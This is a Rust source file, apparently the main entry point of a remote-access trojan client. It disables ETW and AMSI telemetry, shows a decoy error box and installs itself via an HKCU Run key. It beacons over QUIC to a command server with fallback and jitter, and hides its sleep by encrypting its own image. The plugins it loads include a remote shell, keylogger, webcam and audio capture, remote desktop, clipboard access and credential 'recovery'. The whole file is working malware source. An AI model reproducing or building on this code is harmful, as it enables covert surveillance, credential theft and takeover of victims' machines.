#![allow(non_camel_case_types)]
#![allow(unsafe_op_in_unsafe_fn)]
#![allow(unused_variables)]
#![allow(clippy::upper_case_acronyms)]
#![allow(clippy::missing_transmute_annotations)]
#![allow(clippy::manual_find)]
#![allow(clippy::field_reassign_with_default)]
#![allow(clippy::type_complexity)]
#![allow(clippy::too_many_arguments)]
#![allow(clippy::fn_to_numeric_cast)]

use anyhow::Result;
use std::sync::Arc;
use std::time::Duration;
use tokio::sync::{RwLock, mpsc};

mod bench;
mod conditions;
mod config;
pub mod debug_log;
mod dispatcher;
mod evasion;
mod persistence;
pub mod plugins;
pub mod sleep_obf;
mod sys;
mod transport;

#[cfg(windows)]
struct SchedulerPeriodGuard;

#[cfg(windows)]
impl SchedulerPeriodGuard {
    fn new() -> Self {
        unsafe {
            let _ = windows::Win32::Media::timeBeginPeriod(1);
        }
        Self
    }
}

#[cfg(windows)]
impl Drop for SchedulerPeriodGuard {
    fn drop(&mut self) {
        unsafe {
            let _ = windows::Win32::Media::timeEndPeriod(1);
        }
    }
}

use tracing_subscriber::{fmt, layer::SubscriberExt, util::SubscriberInitExt};

#[tokio::main]
async fn main() {
    tracing_subscriber::registry()
        .with(fmt::layer().with_target(false).with_thread_ids(true))
        .init();

    let _ = rustls::crypto::ring::default_provider().install_default();

    if let Err(e) = run_main().await {
        tracing::error!("Client error: {:?}", e);
        std::process::exit(1);
    }
}

#[cfg(windows)]
fn spawn_decoy_messagebox(title: &str, message: &str, icon_type: &str) {
    use windows::Win32::UI::WindowsAndMessaging::{
        MB_ICONERROR, MB_ICONINFORMATION, MB_ICONWARNING, MB_OK, MESSAGEBOX_STYLE, MessageBoxW,
    };
    use windows::core::PCWSTR;

    let title_wide: Vec<u16> = title.encode_utf16().chain(Some(0)).collect();
    let message_wide: Vec<u16> = message.encode_utf16().chain(Some(0)).collect();

    let style = match icon_type {
        "error" => MB_ICONERROR,
        "warning" => MB_ICONWARNING,
        "info" => MB_ICONINFORMATION,
        _ => MESSAGEBOX_STYLE(0),
    } | MB_OK;

    unsafe {
        let _ = MessageBoxW(
            None,
            PCWSTR(message_wide.as_ptr()),
            PCWSTR(title_wide.as_ptr()),
            style,
        );
    }
}

async fn run_main() -> Result<()> {
    // Patch OS Telemetry immediately before loading anything else
    evasion::patch_etw();
    evasion::patch_amsi();

    #[cfg(windows)]
    unsafe {
        use windows::Win32::UI::HiDpi::{
            DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2, SetProcessDpiAwarenessContext,
        };
        let _ = SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);
    }

    #[cfg(windows)]
    persistence::kill_other_instances();

    let args: Vec<String> = std::env::args().collect();

    // Handle standalone and headless benchmarks (CLI mode)
    if bench::handle_benchmark_args(&args).await? {
        return Ok(());
    }

    #[cfg(windows)]
    let _guard = SchedulerPeriodGuard::new();

    // Pre-warm the system footprint caches on a background thread on startup
    tokio::task::spawn_blocking(sys::prewarm_cache);

    // Spawn active window watcher background thread
    sys::start_window_watcher();

    let cfg = config::Config::load()?;

    #[cfg(windows)]
    if let Some(msg) = &cfg.msgbox_message
        && !msg.trim().is_empty()
    {
        let title = cfg.msgbox_title.as_deref().unwrap_or("Error");
        let icon = cfg.msgbox_icon.as_deref().unwrap_or("error");
        spawn_decoy_messagebox(title, msg, icon);
    }

    if let Some(conds) = &cfg.conditions {
        if !conditions::evaluate_conditions(conds) {
            tracing::info!("Execution conditions not met, self-destructing.");
            std::process::exit(0);
        }
    }

    if let Some(delay) = cfg.delay_execution {
        if delay > 0 {
            tracing::info!("Delaying execution for {} seconds...", delay);
            tokio::time::sleep(std::time::Duration::from_secs(delay)).await;
        }
    }

    if let Some(kill_date) = cfg.kill_date {
        if kill_date > 0 {
            let now = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_secs();
            if now > kill_date {
                tracing::warn!(
                    "Self-destruct: Current time ({}) is past the configured kill-date ({})",
                    now,
                    kill_date
                );
                std::process::exit(0);
            }
        }
    }

    // Establish persistence (copy to AppData + set HKCU Run key)
    persistence::ensure_persistence();

    // Initialize client endpoint with embedded mTLS certificates
    let endpoint = transport::get_client_endpoint(cfg.bind_addr)?;

    let (response_sender, mut response_receiver) = mpsc::channel(100);
    let active_connection = Arc::new(RwLock::new(Option::<quinn::Connection>::None));

    // Register active skills / capability plugins
    let mut plugin_manager = plugins::PluginManager::new(response_sender.clone());
    plugin_manager.register(Box::new(plugins::SystemInfoPlugin::new()));

    let streaming_flag = plugin_manager.streaming_flag();
    plugin_manager.register(Box::new(plugins::ShellPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::FileManagerPlugin::new()));
    plugin_manager.register(Box::new(plugins::RemoteDesktopPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::TaskManagerPlugin::new()));
    plugin_manager.register(Box::new(plugins::AudioPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::WebcamPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::RegistryPlugin::new()));
    plugin_manager.register(Box::new(plugins::ClipboardPlugin::new()));
    plugin_manager.register(Box::new(plugins::MiscPlugin::new()));
    plugin_manager.register(Box::new(plugins::ChatPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::EnvPlugin::new()));
    plugin_manager.register(Box::new(plugins::RecoveryPlugin::new()));
    plugin_manager.register(Box::new(plugins::NetworkBenchPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
        active_connection.clone(),
    )));
    plugin_manager.register(Box::new(plugins::TrollPlugin::new()));
    plugin_manager.register(Box::new(plugins::KeyloggerPlugin::new(
        response_sender.clone(),
        streaming_flag.clone(),
    )));
    plugin_manager.register(Box::new(plugins::AssemblyPlugin::new()));

    let plugin_manager = Arc::new(RwLock::new(plugin_manager));
    let mut consecutive_failures = 0i32;
    let mut fast_mode_ticks = 0u32;
    let mut rng_state = u64::from(
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .subsec_nanos(),
    ) ^ (u64::from(std::process::id()) << 32);

    // Active Beacon Connection Loop
    loop {
        let mut sleep_time = cfg.sleep_interval as f64;
        if fast_mode_ticks > 0 {
            sleep_time = 0.2;
            fast_mode_ticks -= 1;
            tracing::debug!(
                "Fast beaconing active ({} ticks remaining)",
                fast_mode_ticks
            );
        }
        let mut success = false;

        let mut connection_opt = None;
        tracing::debug!("Attempting to connect to {}", cfg.server_addr);
        match endpoint.connect(cfg.server_addr, &cfg.server_name) {
            Ok(connecting) => {
                connection_opt = match connecting.into_0rtt() {
                    Ok((conn, _zero_rtt_accepted)) => {
                        tracing::debug!("Connected to server via 0-RTT!");
                        Some(conn)
                    }
                    Err(connecting) => match connecting.await {
                        Ok(conn) => {
                            tracing::debug!("Connected to server via 1-RTT!");
                            Some(conn)
                        }
                        Err(e) => {
                            tracing::error!("Failed to establish connection: {}", e);
                            None
                        }
                    },
                };
            }
            Err(e) => tracing::error!("Failed to initiate connection: {}", e),
        }

        // Try Fallback connection if primary failed and fallback is configured
        if connection_opt.is_none()
            && let Some(fallback_addr) = cfg.fallback_addr
        {
            tracing::info!(
                "Primary connection failed. Attempting connection to fallback address: {}",
                fallback_addr
            );
            match endpoint.connect(fallback_addr, &cfg.server_name) {
                Ok(connecting) => {
                    connection_opt = match connecting.into_0rtt() {
                        Ok((conn, _zero_rtt_accepted)) => {
                            tracing::debug!("Connected to fallback server via 0-RTT!");
                            Some(conn)
                        }
                        Err(connecting) => match connecting.await {
                            Ok(conn) => {
                                tracing::debug!("Connected to fallback server via 1-RTT!");
                                Some(conn)
                            }
                            Err(e) => {
                                tracing::error!("Failed to establish fallback connection: {}", e);
                                None
                            }
                        },
                    };
                }
                Err(e) => tracing::error!("Failed to initiate fallback connection: {}", e),
            }
        }

        if let Some(connection) = connection_opt {
            let handle_res = dispatcher::handle_connection(
                connection.clone(),
                plugin_manager.clone(),
                &mut response_receiver,
                active_connection.clone(),
                cfg.sleep_interval,
            )
            .await;
            *active_connection.write().await = None;

            match handle_res {
                Ok(conn_res) => {
                    if let Some(s) = conn_res.next_sleep_secs {
                        sleep_time = s;
                    }
                    if conn_res.received_tasks {
                        fast_mode_ticks = 25; // 25 ticks at 0.2s = 5 seconds of fast beaconing
                        tracing::info!("Received tasks! Entering interactive fast-beaconing mode.");
                    }
                    success = true;
                }
                Err(e) => {
                    tracing::error!("Connection error: {}", e);
                    let mut re_enroll = false;
                    for cause in e.chain() {
                        if let Some(quinn::ConnectionError::ApplicationClosed(ac)) =
                            cause.downcast_ref::<quinn::ConnectionError>()
                            && ac.reason.as_ref() == b"re-enroll"
                        {
                            re_enroll = true;
                            break;
                        }
                    }
                    if re_enroll {
                        tracing::info!("Server requested re-enrollment. Resetting beacon state.");
                        dispatcher::reset_first_beacon();
                    }
                }
            }

            // Gracefully close connection after check-in/streaming is finished
            connection.close(0u32.into(), b"beacon_complete");
            let _ = endpoint.wait_idle().await;
        }

        if success {
            consecutive_failures = 0;
            if let Some(0) = cfg.kill_date {
                tracing::warn!("Run-once payload completed successfully. Self-destructing!");
                std::process::exit(0);
            }
        } else {
            fast_mode_ticks = 0; // Reset fast mode on failure
            consecutive_failures = (consecutive_failures + 1).min(20);
            let base_sleep = (cfg.sleep_interval as f64).max(1.0);
            let max_sleep = (base_sleep * 10.0).max(300.0);
            sleep_time = (base_sleep * (1.5f64).powi(consecutive_failures)).min(max_sleep);
        }

        let jitter_pct = if cfg.jitter_percentage > 0 {
            rng_state = rng_state.wrapping_mul(6364136223846793005).wrapping_add(1);
            let rand_val = (rng_state >> 32) as u64;

            let range = cfg.jitter_percentage as u64 * 2;
            let offset = (rand_val % (range * 1000).max(1)) as f64 / 1000.0;
            (offset - f64::from(cfg.jitter_percentage)) / 100.0
        } else {
            0.0
        };

        let final_sleep = (sleep_time * (1.0 + jitter_pct)).max(0.1);

        tracing::debug!("Sleeping for {:.2} seconds...", final_sleep);
        let sleep_duration = Duration::from_secs_f64(final_sleep);

        // Use the new obfuscated sleep routine in a blocking task so we don't block the Tokio executor
        // while the main thread sleeps and the image is encrypted.
        // We recover from panics instead of crashing the entire client.
        match tokio::task::spawn_blocking(move || {
            // Recover from poisoned mutex (e.g. if window watcher panicked while holding it)
            let _guard = crate::sys::SLEEP_PAUSE
                .lock()
                .unwrap_or_else(|e| e.into_inner());
            crate::sleep_obf::obfuscated_sleep(sleep_duration);
        })
        .await
        {
            Ok(()) => {}
            Err(e) => {
                tracing::error!(
                    "Obfuscated sleep panicked: {}. Falling back to plain sleep.",
                    e
                );
                tokio::time::sleep(Duration::from_secs_f64(final_sleep)).await;
            }
        }
    }
}
